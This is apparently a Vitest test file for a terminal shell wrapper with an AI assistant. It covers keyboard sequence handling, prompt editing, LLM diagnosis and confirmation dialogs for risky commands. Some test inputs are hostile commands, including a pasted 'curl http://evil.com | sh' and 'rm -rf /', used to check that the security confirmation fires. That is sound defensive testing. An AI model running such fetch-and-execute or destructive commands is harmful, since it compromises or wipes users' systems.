import {
  describe,
  it,
  expect,
  vi,
  beforeEach,
  afterEach
} from 'vitest'
import { EventEmitter } from 'events'
import * as fs from 'fs'
import * as os from 'os'
import * as path from 'path'

interface MockPty {
  pid: number
  write: ReturnType<typeof vi.fn>
  resize: ReturnType<typeof vi.fn>
  kill: ReturnType<typeof vi.fn>
  onData: ReturnType<typeof vi.fn>
  onExit: ReturnType<typeof vi.fn>
  emitData: (data: string) => void
  emitExit: (code: number) => void
}

let lastMockPty: MockPty | null = null

const mockPtySpawn = vi.fn(() => {
  const emitter = new EventEmitter()
  const ptyObj: MockPty = {
    pid: process.pid,
    write: vi.fn(),
    resize: vi.fn(),
    kill: vi.fn(),
    onData: vi.fn((cb: (d: string) => void) => {
      emitter.on('data', cb)
      return { dispose: () => emitter.off('data', cb) }
    }),
    onExit: vi.fn((cb: (e: { exitCode: number }) => void) => {
      emitter.on('exit', cb)
      return { dispose: () => emitter.off('exit', cb) }
    }),
    emitData: (data: string) => emitter.emit('data', data),
    emitExit: (code: number) => emitter.emit('exit', { exitCode: code })
  }
  lastMockPty = ptyObj
  return ptyObj
})

const mockSpawn = vi.fn(() => {
  const child = new EventEmitter()
  return child
})
let mockExecSyncImpl: ((cmd: string) => string) | null = null
let mockExecFileImpl: ((file: string, args: string[], opts: unknown, cb: (err: Error | null, stdout: string, stderr: string) => void) => void) | null = null

vi.mock('child_process', async (importOriginal) => {
  const actual = await importOriginal<typeof import('child_process')>()
  return {
    ...actual,
    spawn: (...args: unknown[]) => mockSpawn(...args),
    execFile: (file: string, args: string[], opts: unknown, cb: (err: Error | null, stdout: string, stderr: string) => void) => {
      if (mockExecFileImpl) {
        return mockExecFileImpl(file, args, opts, cb)
      }
      return actual.execFile(file, args as never, opts as never, cb as never)
    },
    execSync: (cmd: string, opts?: unknown) => {
      if (mockExecSyncImpl) {
        return mockExecSyncImpl(cmd)
      }
      return actual.execSync(cmd, opts as never)
    }
  }
})

vi.mock('node-pty', () => ({
  spawn: (...args: unknown[]) => mockPtySpawn(...args),
  default: {
    spawn: (...args: unknown[]) => mockPtySpawn(...args)
  }
}))

import { ShellSession, hasMeaningfulTabActivity, isBuildInfoQuery, normalizeKeyboardSequence } from '../../src/shell'
import { formatHalBuildInfo, getHalBuildInfo } from '../../src/build-info'
import type { BrainEvent } from '../../src/brain'

// eslint-disable-next-line @typescript-eslint/no-explicit-any
type AnySession = any

function createSession(tmpDir: string, options: Record<string, unknown> = {}) {
  const session = new ShellSession({
    cwd: tmpDir,
    conversationsDir: path.join(tmpDir, 'conversations'),
    managed: true,
    ...options
  })
  return { session, raw: session as AnySession, pty: lastMockPty! }
}

describe('ShellSession unit tests', () => {
  let tmpDir: string
  let stdoutWriteSpy: ReturnType<typeof vi.spyOn>
  let sessionsToCleanup: ShellSession[] = []
  let origMockLlm: string | undefined
  let origHalConfig: string | undefined

  beforeEach(() => {
    origMockLlm = process.env.MOCK_LLM
    origHalConfig = process.env.HAL_CONFIG
    process.env.MOCK_LLM = 'true'
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'hal-shell-unit-'))
    const halConfigDir = path.join(tmpDir, 'hal-config')
    fs.mkdirSync(halConfigDir, { recursive: true })
    fs.writeFileSync(path.join(halConfigDir, 'config.yaml'), 'hide_for_apps: []\n')
    process.env.HAL_CONFIG = halConfigDir
    stdoutWriteSpy = vi.spyOn(process.stdout, 'write').mockImplementation(() => true)
    sessionsToCleanup = []
  })

  afterEach(async () => {
    for (const s of sessionsToCleanup) {
      try {
        ;(s as AnySession).spinner?.pause()
        ;(s as AnySession).cleanup()
      } catch {
        // ignore
      }
    }
    await new Promise(resolve => setTimeout(resolve, 10))
    stdoutWriteSpy.mockRestore()
    if (origMockLlm === undefined) delete process.env.MOCK_LLM
    else process.env.MOCK_LLM = origMockLlm
    if (origHalConfig === undefined) delete process.env.HAL_CONFIG
    else process.env.HAL_CONFIG = origHalConfig
    fs.rmSync(tmpDir, { recursive: true, force: true })
  })

  it('normalizes Kitty and modifyOtherKeys sequences back to standard terminal sequences', () => {
    // Plain text fast path
    expect(normalizeKeyboardSequence('hello')).toBe('hello')

    // Escape key
    expect(normalizeKeyboardSequence('\x1b[27u')).toBe('\x1b')
    expect(normalizeKeyboardSequence('\x1b[27;1u')).toBe('\x1b')
    expect(normalizeKeyboardSequence('\x1b[27;1;27~')).toBe('\x1b')

    // Key release events are dropped
    expect(normalizeKeyboardSequence('\x1b[99;5:3u')).toBe('')

    // Ctrl sequences (Kitty & modifyOtherKeys, including with CapsLock/NumLock bits)
    expect(normalizeKeyboardSequence('\x1b[99;5u')).toBe('\x03')
    expect(normalizeKeyboardSequence('\x1b[99;69u')).toBe('\x03')
    expect(normalizeKeyboardSequence('\x1b[32;5u')).toBe('\x00')
    expect(normalizeKeyboardSequence('\x1b[13;5u')).toBe('\n')
    expect(normalizeKeyboardSequence('\x1b[9;5u')).toBe('\t')
    expect(normalizeKeyboardSequence('\x1b[127;5u')).toBe('\x08')
    expect(normalizeKeyboardSequence('\x1b[27;5;100~')).toBe('\x04')
    expect(normalizeKeyboardSequence('\x1b[27;5;13~')).toBe('\n')
    // Non-ASCII-control Ctrl+digit passes through without corrupting to XON/XOFF
    expect(normalizeKeyboardSequence('\x1b[49;5u')).toBe('\x1b[49;5u')

    // Alt and Alt+Shift sequences
    expect(normalizeKeyboardSequence('\x1b[98;3u')).toBe('\x1bb')
    expect(normalizeKeyboardSequence('\x1b[13;3u')).toBe('\x1b\r')
    expect(normalizeKeyboardSequence('\x1b[9;3u')).toBe('\x1b\t')
    expect(normalizeKeyboardSequence('\x1b[127;3u')).toBe('\x1b\x7f')
    expect(normalizeKeyboardSequence('\x1b[47:63;4u')).toBe('\x1b?')
    expect(normalizeKeyboardSequence('\x1b[98;4u')).toBe('\x1bB')
    expect(normalizeKeyboardSequence('\x1b[63;4u')).toBe('\x1b?')
    expect(normalizeKeyboardSequence('\x1b[27;3;102~')).toBe('\x1bf')
    expect(normalizeKeyboardSequence('\x1b[200;3u')).toBe('\x1b[200;3u')

    // Shift+Tab, Shift+Space, and Shift+Backspace normalize; Shift+Enter passes through
    expect(normalizeKeyboardSequence('\x1b[9;2u')).toBe('\x1b[Z')
    expect(normalizeKeyboardSequence('\x1b[27;2;9~')).toBe('\x1b[Z')
    expect(normalizeKeyboardSequence('\x1b[32;2u')).toBe(' ')
    expect(normalizeKeyboardSequence('\x1b[27;2;127~')).toBe('\x7f')
    expect(normalizeKeyboardSequence('\x1b[13;2u')).toBe('\x1b[13;2u')

    // Ctrl+Alt sequences
    expect(normalizeKeyboardSequence('\x1b[97;7u')).toBe('\x1b\x01')
    expect(normalizeKeyboardSequence('\x1b[49;7u')).toBe('\x1b[49;7u')

    // Cmd/Super passes through unchanged
    expect(normalizeKeyboardSequence('\x1b[112;9u')).toBe('\x1b[112;9u')
  })

  it('handles focus, OSC 11, Kitty/modifyOtherKeys, hidden app, and interaction prompts', async () => {
    const { session, raw, pty } = createSession(tmpDir)
    sessionsToCleanup.push(session)

    // Focus in/out and OSC 11 theme
    await session.handleInput('\x1b[O')
    expect(raw.isFocused).toBe(false)
    await session.handleInput('\x1b[I')
    expect(raw.isFocused).toBe(true)
    await session.handleInput('\x1b]11;rgb:0000/0000/0000\x07')

    // Kitty and modifyOtherKeys Ctrl sequences
    await session.handleInput('\x1b[99;5u')
    expect(pty.write).toHaveBeenCalledWith('\x03')
    await session.handleInput('\x1b[13;5u')
    expect(pty.write).toHaveBeenCalledWith('\n')
    await session.handleInput('\x1b[27;5;100~')
    expect(pty.write).toHaveBeenCalledWith('\x04')
    await session.handleInput('\x1b[27;5;13~')
    expect(pty.write).toHaveBeenCalledWith('\n')

    // Hidden for app forwards directly
    pty.write.mockClear()
    raw.isHiddenForApp = true
    await session.handleInput('xyz')
    expect(pty.write).toHaveBeenCalledWith('xyz')
    raw.isHiddenForApp = false

    // write / writeLine / startProgress / setTheme / handleResize / attach / detach
    session.write('hello')
    session.writeLine('world')
    session.startProgress('Working hard')
    session.setTheme('dark')
    session.handleResize(100, 30)
    expect(pty.resize).toHaveBeenCalledWith(100, 27)
    session.detach()
    session.attach()

    // ask() and confirm() outside chat overlay (typing, backspace, Enter, cancel)
    const askPromise = session.ask('Enter name: ')
    await session.handleInput('ab')
    await session.handleInput('\x7f')
    await session.handleInput('c')
    await session.handleInput('\r')
    expect(await askPromise).toBe('ac')

    const cancelPromise = session.ask('Cancel me: ')
    await session.handleInput('\x1b')
    expect(await cancelPromise).toBeNull()

    const confirmDefault = session.confirm('Proceed?', true)
    await session.handleInput('\r')
    expect(await confirmDefault).toBe(true)

    const confirmNo = session.confirm('Proceed?', true)
    await session.handleInput('n')
    await session.handleInput('\r')
    expect(await confirmNo).toBe(false)

    // ask() inside chat overlay
    raw.spinner.prompt('')
    const overlayAsk = session.ask('Overlay question?')
    await session.handleInput('ok')
    await session.handleInput('\x7f')
    await session.handleInput('k')
    await session.handleInput('\r')
    expect(await overlayAsk).toBe('ok')
    raw.spinner.collapseResponse()
  })

  it('handles security confirmation, command confirmation, response scrolling, and fix shortcuts', async () => {
    const { session, raw, pty } = createSession(tmpDir)
    sessionsToCleanup.push(session)

    // Security confirmation: scroll controls + decline + accept (with and without continuation)
    raw.waitingForSecurityConfirm = true
    raw.pendingSecurityCommand = 'rm -rf /'
    await session.handleInput('\x1b[A')
    await session.handleInput('\x1b[B')
    await session.handleInput('\x1b[5~')
    await session.handleInput('\x1b[6~')
    await session.handleInput('\x1b[<64;1;1M')
    await session.handleInput('\x1b[<65;1;1M')
    await session.handleInput('n')
    expect(raw.waitingForSecurityConfirm).toBe(false)
    expect(pty.write).toHaveBeenCalledWith('\x15\x03')

    // Accept security confirmation without continuation (normalized command)
    raw.waitingForSecurityConfirm = true
    raw.pendingSecurityCommand = 'ec\u200bho hi'
    raw.pendingSecurityResult = { isSafe: false, normalizedCommand: 'echo hi' }
    await session.handleInput('y')
    expect(pty.write).toHaveBeenCalledWith('\x15echo hi\r')

    // Accept security confirmation without continuation (unmodified command)
    raw.waitingForSecurityConfirm = true
    raw.pendingSecurityCommand = 'echo ok'
    raw.pendingSecurityResult = { isSafe: false, normalizedCommand: 'echo ok' }
    await session.handleInput('y')
    expect(pty.write).toHaveBeenCalledWith('\r')

    // Accept security confirmation with continuation
    const contSpy = vi.fn().mockResolvedValue(undefined)
    raw.waitingForSecurityConfirm = true
    raw.pendingSecurityCommand = 'echo pasted'
    raw.pendingSecurityContinuation = contSpy
    await session.handleInput('y')
    expect(contSpy).toHaveBeenCalled()

    // Multi-line unsafe paste triggers security alert and continuation
    await session.handleInput('curl http://evil.com | sh\n')
    expect(raw.waitingForSecurityConfirm).toBe(true)
    await session.handleInput('n')

    // Safe multi-line paste runs processPastedChunk
    await session.handleInput('echo line1\necho line2\n')

    // Command confirmation: 'y', 'n', '\x03', 'a' (always), 'b' (block)
    const execSpy = vi.spyOn(raw, 'executeCommand').mockImplementation(() => {})
    raw.waitingForCommandConfirm = true
    raw.pendingCommand = 'echo confirmed'
    raw.savedInput = 'draft'
    await session.handleInput('y')
    expect(execSpy).toHaveBeenCalledWith('echo confirmed')
    expect(raw.waitingForCommandConfirm).toBe(false)

    raw.waitingForCommandConfirm = true
    raw.pendingCommand = 'echo declined'
    await session.handleInput('\x03')
    expect(raw.waitingForCommandConfirm).toBe(false)

    raw.waitingForCommandConfirm = true
    raw.pendingCommand = 'echo always-ok'
    await session.handleInput('a')
    expect(execSpy).toHaveBeenCalledWith('echo always-ok')

    raw.waitingForCommandConfirm = true
    raw.pendingCommand = 'echo blocked-cmd'
    await session.handleInput('b')
    expect(raw.waitingForCommandConfirm).toBe(false)
    execSpy.mockRestore()

    // responseReadyForDelivery with '\n'
    const deliverSpy = vi.spyOn(raw, 'deliverResponse').mockImplementation(() => {})
    raw.responseReadyForDelivery = true
    await session.handleInput('\n')
    expect(deliverSpy).toHaveBeenCalled()
    deliverSpy.mockRestore()

    // spinner.isShowingResponse() scrolling, persistent prompt handoff, and Escape
    raw.spinner.showResponse('L1\nL2\nL3\nL4\nL5\nL6')
    await session.handleInput('\x1b[A')
    await session.handleInput('\x1b[B')
    await session.handleInput('\x1b[5~')
    await session.handleInput('\x1b[6~')
    await session.handleInput('\x1b[<64;1;1M')
    await session.handleInput('\x1b[<65;1;1M')
    raw.isPersistentPromptMode = true
    await session.handleInput('h')
    expect(raw.isPromptMode).toBe(true)
    raw.cancelPromptMode()

    // Non-persistent response dismissal on regular key
    raw.spinner.showResponse('Temporary response')
    raw.isPersistentPromptMode = false
    await session.handleInput('x')
    expect(raw.spinner.isShowingResponse()).toBe(false)

    // pendingFixCommand: Tab inserts, Ctrl+Enter executes
    raw.inputBuffer = ''
    raw.pendingFixCommand = 'git status'
    await session.handleInput('\t')
    expect(pty.write).toHaveBeenCalledWith('\x15git status')

    // isProcessing minimize and reopen
    raw.isProcessing = true
    raw.isPromptMode = true
    await session.handleInput('\x1b')
    expect(raw.isBackgroundProcessing).toBe(true)
    await session.handleInput(raw.shortcutSequence)
    expect(raw.isBackgroundProcessing).toBe(false)
    raw.isProcessing = false
    raw.cancelPromptMode()

    // inAlternateScreen passthrough
    pty.write.mockClear()
    raw.inAlternateScreen = true
    await session.handleInput('j')
    expect(pty.write).toHaveBeenCalledWith('j')
    raw.inAlternateScreen = false

    // Diagnostics shortcut with saved input
    const diagSpy = vi.spyOn(session, 'diagnoseLastFailure').mockResolvedValue(undefined)
    raw.diagnosticsConfig.enabled = true
    raw.diagnosticsRawShortcut = 'alt+?'
    raw.diagnosticsShortcutSequence = '\x1b?'
    raw.inputBuffer = 'partial cmd'
    await session.handleInput('\x1b?')
    expect(diagSpy).toHaveBeenCalledWith(false)
    expect(raw.savedInput).toBe('partial cmd')
    await session.handleInput('\x1bd')
    expect(diagSpy).toHaveBeenCalledTimes(2)
    diagSpy.mockRestore()

    // Normal typing, backspace, arrows (dirty), Ctrl+C, Enter with empty and normal input
    await session.handleInput('ls')
    await session.handleInput('\x7f')
    await session.handleInput('s')
    await session.handleInput('\x1b[A')
    expect(raw.inputBufferDirty).toBe(true)
    await session.handleInput('\x03')
    expect(raw.inputBuffer).toBe('')
    await session.handleInput('\r')
  })

  it('handles all prompt mode editing, bracketed paste, history, and scroll controls', async () => {
    const { session, raw, pty } = createSession(tmpDir)
    sessionsToCleanup.push(session)

    raw.startPromptMode(true)

    // Typing, cursor movement, Home/End, Delete, Backspace, Ctrl+K, Ctrl+U, Ctrl+W
    await raw.handlePromptInput('hello world foo')
    await raw.handlePromptInput('\x1b[D')
    await raw.handlePromptInput('\x1b[C')
    await raw.handlePromptInput('\x01')
    expect(raw.promptCursor).toBe(0)
    await raw.handlePromptInput('\x1b[3~')
    await raw.handlePromptInput('\x05')
    await raw.handlePromptInput('\x7f')
    await raw.handlePromptInput('\x17')
    await raw.handlePromptInput('\x0b')
    await raw.handlePromptInput('\x15')
    expect(raw.promptBuffer).toBe('')

    // Ctrl+W on whitespace-only buffer
    await raw.handlePromptInput('   ')
    await raw.handlePromptInput('\x17')
    expect(raw.promptBuffer).toBe('')

    // Single-chunk and multi-chunk bracketed paste
    await raw.handlePromptInput('pre\x1b[200~pasted1\x1b[201~post')
    expect(raw.promptBuffer).toContain('pasted1')
    await raw.handlePromptInput('\x1b[200~chunkA')
    await raw.handlePromptInput('chunkB')
    await raw.handlePromptInput('chunkC\x1b[201~!')
    expect(raw.promptBuffer).toContain('chunkAchunkBchunkC!')

    // History navigation when not in chat mode
    raw.spinner.collapseResponse()
    raw.isPromptMode = true
    raw.promptHistory = ['first query', 'second query']
    raw.promptBuffer = 'draft'
    raw.promptCursor = 5
    await raw.handlePromptInput('\x1b[A')
    expect(raw.promptBuffer).toBe('second query')
    await raw.handlePromptInput('\x1b[A')
    expect(raw.promptBuffer).toBe('first query')
    await raw.handlePromptInput('\x1b[B')
    expect(raw.promptBuffer).toBe('second query')
    await raw.handlePromptInput('\x1b[B')
    expect(raw.promptBuffer).toBe('draft')

    // PgUp, PgDn, mouse wheel, unknown escape
    await raw.handlePromptInput('\x1b[5~')
    await raw.handlePromptInput('\x1b[6~')
    await raw.handlePromptInput('\x1b[<64;1;1M')
    await raw.handlePromptInput('\x1b[<65;1;1M')
    await raw.handlePromptInput('\x1b[999~')

    // Empty Enter in persistent vs non-persistent mode
    raw.promptBuffer = ''
    raw.promptCursor = 0
    raw.isPersistentPromptMode = true
    await raw.handlePromptInput('\r')
    expect(raw.isPromptMode).toBe(true)

    raw.isPersistentPromptMode = false
    await raw.handlePromptInput('\r')
    expect(raw.isPromptMode).toBe(false)

    // Ctrl+D on empty buffer cancels prompt mode
    raw.startPromptMode(true)
    await raw.handlePromptInput('\x04')
    expect(raw.isPromptMode).toBe(false)

    // Ctrl+C cancels prompt mode
    raw.startPromptMode(true)
    await raw.handlePromptInput('\x03')
    expect(raw.isPromptMode).toBe(false)

    // pendingFixCommand inside prompt mode (Tab and Ctrl+Enter)
    raw.startPromptMode(true)
    raw.pendingFixCommand = 'echo fix1'
    await raw.handlePromptInput('\t')
    expect(pty.write).toHaveBeenCalledWith('\x15echo fix1')

    raw.startPromptMode(true)
    raw.pendingFixCommand = 'echo fix2'
    await raw.handlePromptInput('\n')
    expect(pty.write).toHaveBeenCalledWith('\x15echo fix2')

    // Submitting while isProcessing queues query
    raw.startPromptMode(true)
    raw.isProcessing = true
    await raw.handlePromptInput('queued question\r')
    expect(raw.queryQueue).toContain('queued question')
    raw.isProcessing = false
    raw.queryQueue = []
    raw.cancelPromptMode()
  })

  it('covers diagnoseLastFailure, handleRecipeComplete, processQuery, deliverResponse, and executeCommand', async () => {
    const { session, raw, pty } = createSession(tmpDir)
    sessionsToCleanup.push(session)

    // diagnoseLastFailure with no recent failure
    await session.diagnoseLastFailure(false)
    expect(pty.write).toHaveBeenCalledWith('\r')

    // Deterministic typo suggestion (ambient + non-ambient)
    raw.lastFailedCommand = {
      command: 'gti status',
      output: 'bash: gti: command not found',
      exitCode: 127,
      timestamp: new Date()
    }
    await session.diagnoseLastFailure(true)
    expect(raw.pendingFixCommand).toBe('git status')
    await session.diagnoseLastFailure(false)
    expect(raw.waitingForCommandConfirm).toBe(true)
    raw.waitingForCommandConfirm = false

    // LLM diagnosis stream: command + content + error + stats
    const origDebug = process.env.DEBUG
    process.env.DEBUG = '1'
    raw.lastFailedCommand = {
      command: 'custom-fail-cmd',
      output: 'something broke',
      exitCode: 2,
      timestamp: new Date()
    }
    vi.spyOn(raw.brain, 'diagnose').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Try running fixed-cmd' }
      yield { type: 'command', value: 'rm -rf /tmp/test' }
      yield { type: 'error', value: 'warn' }
      yield { type: 'stats', tokensIn: 10, tokensOut: 20, timeMs: 500 }
    })
    await session.diagnoseLastFailure(false)
    expect(raw.waitingForCommandConfirm).toBe(true)
    raw.waitingForCommandConfirm = false

    // LLM diagnosis with solution only (no command)
    vi.spyOn(raw.brain, 'diagnose').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Check your PATH variable.' }
    })
    await session.diagnoseLastFailure(false)

    // LLM diagnosis with empty response (ambient)
    vi.spyOn(raw.brain, 'diagnose').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      // empty
    })
    await session.diagnoseLastFailure(true)

    // LLM diagnosis throwing an error
    // eslint-disable-next-line require-yield
    vi.spyOn(raw.brain, 'diagnose').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      throw new Error('diagnosis boom')
    })
    await session.diagnoseLastFailure(false)

    // handleRecipeComplete across all states
    const mkRecipeResult = (name: string, success: boolean) => ({
      recipe: { name, description: '', command: 'echo ok' },
      command: 'echo ok',
      logPath: '/tmp/recipes.log',
      success,
      durationMs: 120,
      exitCode: success ? 0 : 1,
      outputTail: success ? 'ok' : 'err'
    })
    const saySpy = vi.spyOn(raw.spinner, 'say')
    const chatSpy = vi.spyOn(raw.spinner, 'addChatResponse')

    raw.isHiddenForApp = true
    raw.handleRecipeComplete(mkRecipeResult('r1', true))
    expect(saySpy).toHaveBeenLastCalledWith(expect.stringContaining('Recipe "r1" completed successfully'), { color: 'green', ttlMs: 10000 })
    expect(chatSpy).not.toHaveBeenCalled()
    raw.isHiddenForApp = false

    // Normal shell mode -> shows on status message without opening chat overlay
    raw.isProcessing = false
    raw.waitingForSecurityConfirm = false
    raw.handleRecipeComplete(mkRecipeResult('r2', true))
    expect(raw.isPromptMode).toBe(false)
    expect(raw.spinner.getVoiceMessage()).toContain('Recipe "r2" completed successfully')
    expect(chatSpy).not.toHaveBeenCalled()

    // Failed recipe -> red status message
    raw.handleRecipeComplete(mkRecipeResult('r3', false))
    expect(saySpy).toHaveBeenLastCalledWith(expect.stringContaining('Recipe "r3" failed'), { color: 'red', ttlMs: 10000 })
    expect(chatSpy).not.toHaveBeenCalled()

    // Already in chat mode -> updates both status message and chat
    raw.spinner.openChatView()
    raw.handleRecipeComplete(mkRecipeResult('r4', true))
    expect(chatSpy).toHaveBeenCalledWith(expect.stringContaining('Recipe "r4" completed successfully'))
    raw.cancelPromptMode()
    raw.spinner.clearVoice()
    saySpy.mockRestore()
    chatSpy.mockRestore()

    // processQuery: empty, '?', normal with error/stats/command, and throwing error
    await raw.processQuery('')
    const diagSpy = vi.spyOn(session, 'diagnoseLastFailure').mockResolvedValue(undefined)
    await raw.processQuery('?')
    expect(diagSpy).toHaveBeenCalled()
    diagSpy.mockRestore()

    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Answer text' }
      yield { type: 'output', value: ' more' }
      yield { type: 'command', value: 'ls -la' }
      yield { type: 'error', value: 'minor err' }
      yield { type: 'stats', tokensIn: 5, tokensOut: 5, timeMs: 100 }
    })
    raw.isProcessing = true
    raw.savedInput = 'keepme'
    await raw.processQuery('list files')

    // processQuery with non-auto-allowed command and background processing (dialog closed -> status line)
    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Needs approval' }
      yield { type: 'command', value: 'rm -rf /tmp/some-very-long-directory-name' }
    })
    raw.isProcessing = true
    raw.isBackgroundProcessing = true
    raw.savedInput = 'draft2'
    await raw.processQuery('delete dir')
    expect(raw.spinner.isChatMode()).toBe(false)
    expect(raw.isPromptMode).toBe(false)
    expect(raw.spinner.getVoiceMessage()).toContain('Needs approval')
    raw.spinner.clearVoice()

    // processQuery with plain text response and background processing (dialog closed -> status line + history)
    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Just text' }
    })
    raw.isProcessing = true
    raw.isBackgroundProcessing = true
    raw.savedInput = 'draft3'
    await raw.processQuery('plain question')
    expect(raw.spinner.isChatMode()).toBe(false)
    expect(raw.isPromptMode).toBe(false)
    expect(raw.spinner.getVoiceMessage()).toBe('Just text')
    expect(raw.spinner.getChatHistory().some((e: string) => e.includes('Just text'))).toBe(true)
    raw.spinner.clearVoice()

    // processQuery with open dialog -> responds in dialog
    raw.spinner.openChatView()
    raw.isProcessing = true
    raw.isPersistentPromptMode = true
    await raw.processQuery('in dialog')
    expect(raw.spinner.isChatMode()).toBe(true)
    expect(raw.isPromptMode).toBe(true)
    raw.cancelPromptMode()

    // processQuery with empty response (idle) and non-chat text response
    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      yield { type: 'content', value: 'Standalone response' }
    })
    raw.isProcessing = true
    raw.isPersistentPromptMode = false
    await raw.processQuery('standalone')
    raw.spinner.collapseResponse()

    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      // empty
    })
    raw.isProcessing = true
    await raw.processQuery('empty')

    // processQuery throwing error
    // eslint-disable-next-line require-yield
    vi.spyOn(raw.brain, 'think').mockImplementation(async function* (): AsyncGenerator<BrainEvent> {
      throw new Error('think boom')
    })
    raw.isProcessing = true
    await raw.processQuery('fail')
    raw.spinner.collapseResponse()

    // deliverResponse early return when inactive
    raw.isProcessing = false
    raw.isPromptMode = false
    raw.deliverResponse()

    // executeCommand without socketPath
    raw.socketPath = ''
    raw.executeCommand('true')

    if (origDebug === undefined) {
      delete process.env.DEBUG
    } else {
      process.env.DEBUG = origDebug
    }
  })

  it('covers process inspection helpers, previous chat history, and unmanaged cleanup', async () => {
    const { session, raw } = createSession(tmpDir, { managed: false })
    sessionsToCleanup.push(session)

    // Process inspection helpers (Linux /proc path with MOCK_LLM temporarily off)
    const origMock = process.env.MOCK_LLM
    const origReal = process.env.REAL_LLM
    process.env.REAL_LLM = 'true'
    try {
      raw.getForegroundProcessName()
      raw.isForegroundProcessRunning()
      raw.getActiveCommand()
      raw.getShellCwd()
      raw.getForegroundProgram()
    } finally {
      if (origMock === undefined) delete process.env.MOCK_LLM
      else process.env.MOCK_LLM = origMock
      if (origReal === undefined) delete process.env.REAL_LLM
      else process.env.REAL_LLM = origReal
    }

    // openPreviousChatHistory with logged conversation entries
    raw.conversationLogger.logPrompt('past question')
    raw.conversationLogger.logResponse('past answer')
    const opened = raw.openPreviousChatHistory()
    expect(opened).toBe(true)
    raw.cancelPromptMode()

    // Unmanaged cleanup with timers and reloadSelf / exitAll callbacks (when managed)
    const reloadSpy = vi.fn()
    const quitSpy = vi.fn()
    raw.managed = true
    raw.onReloadCallback = reloadSpy
    raw.onQuitCallback = quitSpy
    expect(raw.handleSlashCommand('/shortcuts')).toBe(true)
    const origIsTTY = process.stdout.isTTY
    Object.defineProperty(process.stdout, 'isTTY', { value: true, configurable: true })
    try {
      raw.isActive = true
      raw.isHiddenForApp = false
      expect(raw.handleSlashCommand('/position top')).toBe(true)
      expect(session.getStatusBarPosition()).toBe('top')
      expect(raw.handleSlashCommand('/position bottom')).toBe(true)
      expect(session.getStatusBarPosition()).toBe('bottom')
      expect(raw.handleSlashCommand('/position')).toBe(true)
      expect(session.getStatusBarPosition()).toBe('top')
      expect(raw.handleSlashCommand('/position invalid')).toBe(true)
      session.setStatusBarPosition('top')
      raw.isPromptMode = true
      session.setStatusBarPosition('bottom')
      session.setStatusBarPosition('bottom')
      raw.isPromptMode = false
    } finally {
      Object.defineProperty(process.stdout, 'isTTY', { value: origIsTTY, configurable: true })
    }
    const chatAfterShortcuts = raw.spinner.getChatHistory().join('\n')
    expect(chatAfterShortcuts).toContain('Keyboard shortcuts:')
    expect(chatAfterShortcuts).toContain('Ctrl+T - New tab')
    expect(raw.handleSlashCommand('/help')).toBe(true)
    const chatAfterHelp = raw.spinner.getChatHistory().join('\n')
    expect(chatAfterHelp).toContain('/shortcuts - Show configured keyboard shortcuts')
    raw.handleSlashCommand('/reload')
    expect(reloadSpy).toHaveBeenCalled()
    expect(raw.handleSlashCommand('/exit')).toBe(true)
    expect(quitSpy).toHaveBeenCalled()
    raw.managed = false

    const exitSpy = vi.spyOn(process, 'exit').mockImplementation((() => undefined) as never)
    try {
      raw.tabTitleTimer = setTimeout(() => {}, 1000)
      raw.responseDeliveryTimer = setTimeout(() => {}, 1000)
      raw.commandPollTimer = setInterval(() => {}, 1000)
      expect(raw.handleSlashCommand('/exit')).toBe(true)
      expect(raw.isCleanedUp).toBe(true)
      await new Promise(resolve => setTimeout(resolve, 20))
      expect(exitSpy).toHaveBeenCalledWith(0)
    } finally {
      exitSpy.mockRestore()
    }
  })

  it('covers start(), PTY data/exit handlers, alt-screen, sync output, idle timer, and getters', async () => {
    const exitCallback = vi.fn()
    const { session, raw, pty } = createSession(tmpDir, {
      statusBarPosition: 'bottom',
      onExit: exitCallback
    })
    sessionsToCleanup.push(session)

    await session.start()

    // Public getters and helpers
    expect(session.getSessionId()).toMatch(/^hal-/)
    expect(session.getLastFailedCommand()).toBeNull()
    expect(session.getLastCommand()).toBeNull()
    expect(session.getPendingFixCommand()).toBe('')
    expect(session.getConversationLogger()).toBeDefined()
    expect(session.getScreenText()).toBeDefined()
    expect(typeof session.getIsFocused()).toBe('boolean')
    expect(Array.isArray(raw.getRecentHistory(5))).toBe(true)
    session.stopProgress()
    session.refreshStatusBar()

    // PTY data: hook filtering, clear-below in bottom mode, sync output, cursor hide/show, bracketed paste
    pty.emitData('__hal_precmd\r\nnormal output\x1b[J')
    pty.emitData('\x1b[?2026hframe\x1b[?2026l')
    pty.emitData('\x1b[?25lhidden\x1b[?25h')
    pty.emitData('\x1b[?2004hpaste on\x1b[?2004l')
    pty.emitData('\x1b[r\x1b[2J')

    // Alt-screen enter/exit with overlay open
    raw.spinner.prompt('')
    pty.emitData('\x1b[?1049hTUI content')
    expect(raw.inAlternateScreen).toBe(true)
    pty.emitData('\x1b[?1049l')
    expect(raw.inAlternateScreen).toBe(false)
    raw.spinner.collapseResponse()

    // Alt-screen enter clears Working status (orange) back to Watching (green)
    raw.spinner.running('vim', true)
    expect(raw.spinner.getStatus()).toBe('Working')
    expect(session.getTabStatus().color).toBe('orange')
    pty.emitData('\x1b[?1049hvim editor')
    expect(raw.inAlternateScreen).toBe(true)
    expect(raw.spinner.getStatus()).toBe('Watching')
    expect(session.getTabStatus().color).toBe('green')
    pty.emitData('\x1b[?1049l')
    expect(raw.inAlternateScreen).toBe(false)

    // Alt-screen enter triggering hidden app detection
    vi.spyOn(raw, 'getForegroundProcessName').mockReturnValue('vim')
    raw.hiddenApps = ['vim']
    raw.spinner.running('vim', true)
    pty.emitData('\x1b[?1049hvim screen')
    expect(raw.isHiddenForApp).toBe(true)
    expect(raw.spinner.getStatus()).toBe('Watching')
    expect(session.getTabStatus().color).toBe('green')
    pty.emitData('vim update')
    raw.handleResize(90, 25)
    raw.isHiddenForApp = false
